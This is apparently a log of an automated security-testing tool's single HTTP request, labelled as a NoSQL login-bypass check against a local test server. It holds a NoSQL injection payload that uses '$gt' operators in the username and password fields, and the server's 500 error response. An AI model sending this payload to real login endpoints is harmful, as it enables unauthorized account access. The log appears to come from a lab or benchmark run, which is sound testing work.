# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: nosql_gt_login_bypass
- **Call ID**: 3KXUsRew7bbFczknHHHtMwYCXRQ

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"username":{"$gt":""},"password":{"$gt":""}}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/login
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/login)
[info] request packet (272 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 45

{"username":{"$gt":""},"password":{"$gt":""}}
[info] remote 127.0.0.1:5003 is open
[info] dns: 178ns, connect: 317.992µs, server: 8.977483ms, total: 20.734459ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:272] saved to /home/djx/yakit-projects/temp/http-request-4215514268.txt
[info] response packet [size:458] saved to /home/djx/yakit-projects/temp/http-response-3087485139.txt
[info] response packet (458 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 07 Dec 2026 07:26:52 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
